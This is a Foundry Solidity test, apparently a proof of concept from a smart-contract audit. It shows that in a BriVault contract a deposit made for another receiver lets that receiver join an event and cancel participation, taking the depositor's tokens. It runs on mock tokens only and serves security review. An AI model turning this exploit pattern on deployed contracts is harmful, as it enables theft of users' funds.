// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import {Test, console} from "forge-std/Test.sol";
import {BriVault} from "../src/briVault.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {MockERC20} from "./MockErc20.t.sol";
contract Poc4 is Test {
    function test_R8_receiver_mismatch() public {
        address alice = makeAddr("alice"); address bob = makeAddr("bob");
        MockERC20 t = new MockERC20("M","M"); t.mint(alice, 100 ether);
        uint256 start = block.timestamp + 2 days;
        BriVault v = new BriVault(IERC20(address(t)), 150, start, makeAddr("fee"), 0.0002 ether, start + 31 days);
        vm.prank(alice); t.approve(address(v), type(uint256).max);
        vm.prank(alice); v.deposit(5 ether, bob);
        console.log("alice shares:", v.balanceOf(alice), " bob shares:", v.balanceOf(bob));
        vm.prank(alice); vm.expectRevert(); v.joinEvent(0);             // alice cannot join
        vm.prank(bob); v.joinEvent(0);                                   // bob joins with 0 shares
        console.log("bob recorded shares:", v.userSharesToCountry(bob, 0));
        // bob can cancel and take alice's money
        vm.prank(bob); v.cancelParticipation();
        console.log("bob (never paid) received:", t.balanceOf(bob));
    }
}
